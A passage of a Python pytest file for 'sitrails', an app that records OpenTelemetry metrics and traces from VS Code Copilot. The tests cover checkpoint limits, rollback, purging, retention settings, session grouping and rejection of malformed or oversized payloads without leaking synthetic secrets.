    monkeypatch.setattr("sitrails.storage.MAX_TEMP_SOURCE_REVISIONS", 2)
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    configured = replace(settings, otel_enabled=True)
    original = Store.import_session

    def legacy_import(self, batch, **kwargs):
        kwargs.pop("temporary_metric_stream", None)
        return original(self, batch, **kwargs)

    monkeypatch.setattr(Store, "import_session", legacy_import)
    old = create_app(configured)
    async with old.router.lifespan_context(old):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=old), base_url="http://127.0.0.1:8000",
        ) as client:
            for offset in (0, 1):
                assert (await client.post("/v1/metrics", json=metric_at(offset))).is_success
    monkeypatch.setattr(Store, "import_session", original)

    app = create_app(configured)
    trail_id = uuid5(NAMESPACE_URL, "sitrails:copilot-otel-metrics:copilot-chat")
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            assert (await client.post("/v1/metrics", json=metric_at(0))).is_success
            assert app.state.store.trails()["total"] == 0
            assert (await client.post("/v1/metrics", json=metric_at(2))).is_success
            assert app.state.store.trail(trail_id)["event_count"] == 1
            assert (await client.post("/v1/metrics", json=metric_at(1))).is_success
            assert app.state.store.trail(trail_id)["event_count"] == 1


async def test_temporary_metrics_reindexes_legacy_after_downgrade(
    settings, monkeypatch, metrics_clock,
):
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    configured = replace(settings, otel_enabled=True)
    original = Store.import_session

    def legacy_import(self, batch, **kwargs):
        kwargs.pop("temporary_metric_stream", None)
        return original(self, batch, **kwargs)

    for offset, old_version in ((0, True), (1, False), (2, True)):
        monkeypatch.setattr(Store, "import_session", legacy_import if old_version else original)
        app = create_app(configured)
        async with app.router.lifespan_context(app):
            async with httpx.AsyncClient(
                transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
            ) as client:
                assert (await client.post("/v1/metrics", json=metric_at(offset))).is_success
    monkeypatch.setattr(Store, "import_session", original)
    upgraded = create_app(configured)
    async with upgraded.router.lifespan_context(upgraded):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=upgraded), base_url="http://127.0.0.1:8000",
        ) as client:
            assert (await client.post("/v1/metrics", json=metric_at(2))).is_success
            assert upgraded.state.store.trails()["total"] == 0
            assert (await client.post("/v1/metrics", json=metric_at(3))).is_success
    restarted = create_app(configured)
    async with restarted.router.lifespan_context(restarted):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=restarted), base_url="http://127.0.0.1:8000",
        ) as client:
            assert (await client.post("/v1/metrics", json=metric_at(2))).is_success
            assert restarted.state.store.trails()["total"] == 0


async def test_temporary_metrics_checkpoint_failure_rolls_back_events(
    settings, monkeypatch, metrics_clock,
):
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))

    def fail(db, checkpoint):
        raise sqlite3.OperationalError("synthetic checkpoint failure")

    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            with monkeypatch.context() as patch:
                patch.setattr(TemporaryStore, "_write_durable_checkpoint", staticmethod(fail))
                assert (await client.post("/v1/metrics", json=metric_at(0))).status_code == 503
            assert app.state.store.trails()["total"] == 0
            with app.state.store.connection() as db:
                assert db.execute(
                    "SELECT count(*) FROM metric_checkpoint_revisions",
                ).fetchone()[0] == 0
            assert (await client.post("/v1/metrics", json=metric_at(0))).is_success
            assert app.state.store.trails()["total"] == 1


@pytest.mark.parametrize("managed", [False, True])
async def test_temporary_metrics_purge_removes_index(settings, metrics_clock, managed):
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            assert (await client.post("/v1/metrics", json=metric_at(0))).is_success
        with app.state.store.connection() as db:
            assert db.execute("SELECT count(*) FROM metric_checkpoint_revisions").fetchone()[0] == 1
    store = Store(settings.home)
    operation_id = str(uuid4()) if managed else None
    if operation_id is not None:
        store.queue_purge(operation_id)
    store.purge_evidence(operation_id)
    with store.connection() as db:
        assert db.execute("SELECT count(*) FROM metric_checkpoint_revisions").fetchone()[0] == 0


async def test_temporary_metrics_accept_oversized_timestamp_group_and_report_overflow(
    settings, monkeypatch, metrics_clock,
):
    monkeypatch.setattr("sitrails.storage.MAX_TEMP_SOURCE_REVISIONS", 2)
    monkeypatch.setattr("sitrails.storage.MAX_TEMP_GLOBAL_METRIC_REVISIONS", 2)
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    request = metric_at(0)
    points = request["resourceMetrics"][0]["scopeMetrics"][0]["metrics"][0]["sum"]["dataPoints"]
    points.extend([deepcopy(points[0]), deepcopy(points[0])])
    points[1]["asInt"] = "3"
    points[2]["asInt"] = "4"
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            assert (await client.post("/v1/metrics", json=request)).is_success
            assert (await client.post("/v1/metrics", json=request)).is_success
            trail_id = uuid5(NAMESPACE_URL, "sitrails:copilot-otel-metrics:copilot-chat")
            assert app.state.store.trail(trail_id)["event_count"] == 3
            status = (await client.get("/api/status")).json()
            assert status["otel"]["metrics"]["temporary_checkpoints"] == {
                "count": 3, "limit": 2, "overflow": 1,
            }
            assert status["otel"]["metrics"]["rejected_batches"] == 0
            assert (await client.post("/v1/metrics", json=metric_at(1))).is_success
            assert app.state.store.trail(trail_id)["event_count"] == 4
            assert (await client.post("/v1/metrics", json=metric_at(0))).status_code == 503
            status = (await client.get("/api/status")).json()
            assert status["otel"]["metrics"]["temporary_checkpoints"] == {
                "count": 1, "limit": 2, "overflow": 0,
            }
            assert status["otel"]["metrics"]["rejected_batches"] == 1
            assert status["otel"]["metrics"]["received_points"] == 7


async def test_temporary_metrics_evicts_complete_timestamp_ties(
    settings, monkeypatch, metrics_clock,
):
    monkeypatch.setattr("sitrails.storage.MAX_TEMP_SOURCE_REVISIONS", 2)
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            for request in (metric_at(0), metric_at(0, "3"), metric_at(1)):
                assert (await client.post("/v1/metrics", json=request)).is_success
            with app.state.store.connection() as db:
                assert db.execute(
                    "SELECT count(*) FROM metric_checkpoint_revisions WHERE timestamp IS NOT NULL",
                ).fetchone()[0] == 1
            assert (await client.post("/v1/metrics", json=metric_at(0))).status_code == 503
            assert (await client.post("/v1/metrics", json=metric_at(2))).is_success


async def test_temporary_metric_windows_are_isolated_by_service(
    settings, monkeypatch, metrics_clock,
):
    monkeypatch.setattr("sitrails.storage.MAX_TEMP_SOURCE_REVISIONS", 1)
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    other = metric_at(0)
    other["resourceMetrics"][0]["resource"]["attributes"] = [attr("service.name", "other-service")]
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            for request in (metric_at(0), metric_at(1), other):
                assert (await client.post("/v1/metrics", json=request)).is_success
            assert (await client.post("/v1/metrics", json=metric_at(0))).status_code == 503
            other_trail = uuid5(NAMESPACE_URL, "sitrails:copilot-otel-metrics:other-service")
            assert app.state.store.trail(other_trail)["event_count"] == 1


async def test_temporary_metrics_reject_late_unknown_point_without_partial_import(
    settings, monkeypatch, metrics_clock,
):
    monkeypatch.setattr("sitrails.storage.MAX_TEMP_SOURCE_REVISIONS", 2)
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    trail_id = uuid5(NAMESPACE_URL, "sitrails:copilot-otel-metrics:copilot-chat")
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            for offset in (0, 1, 2):
                assert (await client.post("/v1/metrics", json=metric_at(offset))).is_success
            mixed = metric_at(3)
            points = mixed["resourceMetrics"][0]["scopeMetrics"][0]["metrics"][0]["sum"][
                "dataPoints"
            ]
            late = metric_at(0, "9")
            points.append(late["resourceMetrics"][0]["scopeMetrics"][0]["metrics"][0]["sum"][
                "dataPoints"
            ][0])
            assert (await client.post("/v1/metrics", json=mixed)).status_code == 503
            assert app.state.store.trail(trail_id)["event_count"] == 3
            assert (await client.post("/v1/metrics", json=metric_at(3))).is_success
            assert app.state.store.trail(trail_id)["event_count"] == 4


async def test_temporary_metrics_reject_future_timestamps_without_poisoning_cutoff(
    settings, monkeypatch,
):
    monkeypatch.setattr("sitrails.storage.MAX_TEMP_SOURCE_REVISIONS", 2)
    clock = datetime.fromtimestamp(int(TIMESTAMP) / 1_000_000_000, UTC)
    monkeypatch.setattr("sitrails.storage.now", lambda: clock)
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    trail_id = uuid5(NAMESPACE_URL, "sitrails:copilot-otel-metrics:copilot-chat")
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            assert (await client.post("/v1/metrics", json=metric_at(0))).is_success
            assert (await client.post("/v1/metrics", json=metric_at(300))).is_success
            rejected = await client.post("/v1/metrics", json=metric_at(301))
            assert rejected.status_code == 503
            assert "too far in the future" in rejected.text
            assert (await client.post("/v1/metrics", json=metric_at(1))).is_success
            assert app.state.store.trail(trail_id)["event_count"] == 3


@pytest.mark.parametrize("checkpoint", [
    {},
    {"cutoff": "", "legacy_digest": None},
    {"cutoff": "invalid", "legacy_digest": None},
    {"cutoff": None, "legacy_digest": "invalid"},
])
async def test_temporary_metrics_invalid_checkpoint_is_reported(settings, checkpoint):
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    trail_id = uuid5(NAMESPACE_URL, "sitrails:copilot-otel-metrics:copilot-chat")
    source = "temporary-metric-revisions:" + hashlib.sha256(str(trail_id).encode()).hexdigest()
    with app.state.store.connection() as db:
        app.state.store._checkpoint(db, (source, checkpoint))
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            response = await client.post("/v1/metrics", json=metric_at(0))
            assert response.status_code == 503
            assert "Invalid temporary metric checkpoint" in response.text
            assert app.state.store.trails()["total"] == 0


async def test_temporary_metrics_missing_state_is_reported(settings, metrics_clock):
    Store(settings.home).save_preferences({"audit_trails_enabled": False})
    app = create_app(replace(settings, otel_enabled=True))
    trail_id = uuid5(NAMESPACE_URL, "sitrails:copilot-otel-metrics:copilot-chat")
    source = "temporary-metric-revisions:" + hashlib.sha256(str(trail_id).encode()).hexdigest()
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            assert (await client.post("/v1/metrics", json=metric_at(0))).is_success
            with app.state.store.connection() as db:
                db.execute("DELETE FROM source_cursors WHERE source=?", (source,))
            response = await client.post("/v1/metrics", json=metric_at(1))
            assert response.status_code == 503
            assert "checkpoint state is missing" in response.text
            assert app.state.store.trail(trail_id)["event_count"] == 1


@pytest.mark.parametrize("redaction_enabled", [True, False])
async def test_metrics_across_retention_modes(settings, monkeypatch, redaction_enabled):
    monkeypatch.setattr("sitrails.storage.MAX_TEMP_SOURCE_REVISIONS", 2)
    timestamp = str(time.time_ns() - 10_000_000_000)
    app = create_app(replace(settings, otel_enabled=True))
    trail_id = uuid5(NAMESPACE_URL, "sitrails:copilot-otel-metrics:copilot-chat")
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
        ) as client:
            preferences = (await client.get("/api/settings")).json()["preferences"]
            preferences["redaction_enabled"] = redaction_enabled
            assert (await client.put("/api/settings", json=preferences)).is_success
            assert (await client.post(
                "/v1/metrics", json=metric_at(0, timestamp=timestamp),
            )).is_success
            preferences["audit_trails_enabled"] = False
            assert (await client.put("/api/settings", json=preferences)).is_success
            for offset in (0, 1, 2, 3):
                assert (await client.post(
                    "/v1/metrics", json=metric_at(offset, timestamp=timestamp),
                )).is_success
            assert app.state.store.trail(trail_id)["event_count"] == 4
            with app.state.store.connection() as db:
                assert db.execute("SELECT count(*) FROM events").fetchone()[0] == 1
            preferences["audit_trails_enabled"] = True
            assert (await client.put("/api/settings", json=preferences)).is_success
            assert (await client.post(
                "/v1/metrics", json=metric_at(3, timestamp=timestamp),
            )).is_success
            with app.state.store.connection() as db:
                assert db.execute("SELECT count(*) FROM events").fetchone()[0] == 1
            assert (await client.post(
                "/v1/metrics", json=metric_at(20, timestamp=timestamp),
            )).is_success
            with app.state.store.connection() as db:
                assert db.execute("SELECT count(*) FROM events").fetchone()[0] == 2


@pytest.mark.asyncio
async def test_agent_glass_groups_otlp_traces_by_vscode_window(settings):
    app = create_app(replace(settings, otel_enabled=True))
    for trace_id, window_id in (
        ("1" * 32, "stable-window"),
        ("2" * 32, "insiders-window"),
        ("3" * 32, "stable-window"),
    ):
        response = await post_traces(
            app,
            json.dumps(trace_request(trace_id, window_id)).encode(),
        )
        assert response.status_code == 200

    glass = app.state.agent_glass.snapshot()
    sessions = glass["sessions"]
    assert len(sessions) == 2
    assert all(str(session["agent"]).startswith("VS Code Copilot · ") for session in sessions)
    item_counts = sorted(len(session["items"]) for session in sessions)
    assert item_counts[1] > item_counts[0]
    assert all(session["title"] == "Inspect [REDACTED]" for session in sessions)


@pytest.mark.asyncio
async def test_agent_glass_retirement_preserves_trail_and_exposes_api_metadata(settings):
    app = create_app(replace(settings, otel_enabled=True))
    assert (await post_traces(app, json.dumps(trace_request()).encode())).is_success
    store = app.state.store
    trail_id = UUID(TRACE_ID)
    evidence = store.export(trail_id)
    glass = app.state.agent_glass
    original_id = next(iter(glass.sessions))
    before = glass.cursor
    timestamp = datetime(2026, 1, 1, tzinfo=UTC)
    for index in range(256):
        sdk_trail = uuid4()
        event = Event(
            trail_id=sdk_trail,
            timestamp=timestamp,
            source=Source(type="test", name="Copilot SDK session", instance=str(index)),
            actor=Actor(type="model", name="synthetic"),
            kind="assistant.turn_start",
            subject="synthetic",
            attributes={"sdk_request_id": "request", "turn_id": "turn"},
        )
        glass.sync_copilot(TrailImport(
            trail_id=sdk_trail,
            events=[(event, None)],
            relationships=[],
            status="active",
            request_count=1,
            model="synthetic",
            started_at=timestamp,
            last_activity=timestamp,
        ))
    assert original_id not in glass.sessions
    assert store.export(trail_id) == evidence
    async with httpx.AsyncClient(
        transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
    ) as client:
        response = await client.get(f"/api/agent-glass?since={before}")
    assert response.status_code == 200
    result = response.json()
    assert result["retired_session_count"] == 1
    assert result["retired_active_session_count"] == 0
    assert result["preview_coverage_incomplete"] is True
    assert len(result["retained_sessions"]) == 256
    assert str(original_id) not in {
        session["session_id"] for session in result["retained_sessions"]
    }


@pytest.mark.asyncio
async def test_glass_snapshot_limit_does_not_remove_otel_evidence(settings, monkeypatch):
    monkeypatch.setattr("sitrails.agent_glass.MAX_SESSION_SNAPSHOT_SIGNATURES", 1)
    app = create_app(replace(settings, otel_enabled=True))
    assert (await post_traces(app, json.dumps(trace_request()).encode())).is_success
    evidence = app.state.store.export(UUID(TRACE_ID))
    assert "Visible answer" in json.dumps(evidence)
    assert CANARY not in json.dumps(evidence)
    session = app.state.agent_glass.snapshot()["sessions"][0]
    assert session["snapshot_limit_reached"] is True
    assert session["truncated"] is True
    assert len(app.state.agent_glass.sessions[UUID(session["session_id"])].snapshot_signatures) == 1
    async with httpx.AsyncClient(
        transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000",
    ) as client:
        response = await client.get("/api/agent-glass")
    assert response.json()["sessions"][0]["snapshot_limit_reached"] is True
    assert app.state.store.export(UUID(TRACE_ID)) == evidence


@pytest.mark.asyncio
async def test_otel_title_ignores_system_messages_and_stays_stable(settings):
    app = create_app(replace(settings, otel_enabled=True))
    trace = trace_request()
    spans = trace["resourceSpans"][0]["scopeSpans"][0]["spans"]
    for attribute in spans[0]["attributes"]:
        if attribute["key"] == "gen_ai.input.messages":
            attribute["value"]["stringValue"] = json.dumps(
                [
                    {"role": "system", "content": "Do not use these system instructions"},
                    {
                        "role": "user",
                        "parts": [{"type": "text", "content": "Fix the login flow"}],
                    },
                ]
            )
    assert (await post_traces(app, json.dumps(trace).encode())).is_success
    snapshot = app.state.agent_glass.snapshot()["sessions"][0]
    assert snapshot["title"] == "Fix the login flow"
    later = trace_request("4" * 32)
    assert (await post_traces(app, json.dumps(later).encode())).is_success
    assert app.state.agent_glass.snapshot()["sessions"][0]["title"] == "Fix the login flow"


@pytest.mark.asyncio
async def test_agent_glass_does_not_create_empty_otel_sessions(settings):
    app = create_app(replace(settings, otel_enabled=True, capture_content=False))
    trace = trace_request()
    trace["resourceSpans"][0]["scopeSpans"][0]["spans"] = [
        trace["resourceSpans"][0]["scopeSpans"][0]["spans"][1]
    ]
    response = await post_traces(app, json.dumps(trace).encode())
    assert response.status_code == 200
    assert app.state.agent_glass.snapshot()["sessions"] == []


@pytest.mark.asyncio
async def test_otlp_rejects_oversize_and_invalid_payload(settings):
    configured = replace(settings, otel_enabled=True, otel_max_body_bytes=1024)
    app = create_app(configured)
    too_large = await post_traces(app, b" " * 1025)
    assert too_large.status_code == 413
    malformed = await post_traces(app, b"{")
    assert malformed.status_code == 400


@pytest.mark.parametrize("count", [True, -1, 1.5, 10**12 + 1, "123"])
async def test_otlp_rejects_invalid_token_counters_without_persisting(settings, count):
    app = create_app(replace(settings, otel_enabled=True))
    request = trace_request()
    chat = request["resourceSpans"][0]["scopeSpans"][0]["spans"][1]
    chat["attributes"].append(
        {
            "key": "gen_ai.usage.cache_read.input_tokens",
            "value": {
                "boolValue": count
            } if isinstance(count, bool) else {
                "doubleValue": count
            } if isinstance(count, float) else {
                "stringValue": count
            } if isinstance(count, str) else {
                "intValue": str(count)
            },
        }
    )
    response = await post_traces(app, json.dumps(request).encode())
    assert response.status_code == 400
    assert "Invalid OTLP token counter" in response.text
    assert app.state.store.trails()["total"] == 0


async def test_otlp_rejections_are_visible_without_payload_or_secret_content(settings):
    app = create_app(replace(settings, otel_enabled=True, otel_max_body_bytes=1024))
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:8000",
        ) as client:
            assert (
                await client.post(
                    "/v1/traces", content=b'{"password":"synthetic-secret"', headers={
                        "content-type": "application/json"
                    }
                )
            ).status_code == 400
            assert (
                await client.post("/v1/metrics", content=b"x" * 1025)
            ).status_code == 413
            assert (
                await client.post("/v1/traces", json={})
            ).is_success
            status = (await client.get("/api/status")).json()["otel"]
            assert status["traces"]["received_batches"] == 1
            assert status["traces"]["rejected_batches"] == 1
            assert status["traces"]["last_error"] == "Malformed OTLP trace payload"
            assert status["metrics"]["received_batches"] == 0
            assert status["metrics"]["rejected_batches"] == 1
            assert "body limit" in status["metrics"]["last_error"]
            assert "synthetic-secret" not in json.dumps(status)


async def test_otlp_storage_failure_is_reported_in_receiver_diagnostics(settings, monkeypatch):
    import sqlite3

    app = create_app(replace(settings, otel_enabled=True))

    def unavailable(_):
        raise sqlite3.OperationalError("synthetic-private-path")

    monkeypatch.setattr(app.state.store, "import_session", unavailable)
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:8000",
        ) as client:
            response = await client.post("/v1/traces", json=trace_request())
            assert response.status_code == 503
            status = (await client.get("/api/status")).json()["otel"]["traces"]
            assert status["rejected_batches"] == 1
            assert status["received_batches"] == 0
            assert status["last_error"] == "Recorder storage failed during trace export"
            assert "synthetic-private-path" not in json.dumps(status)
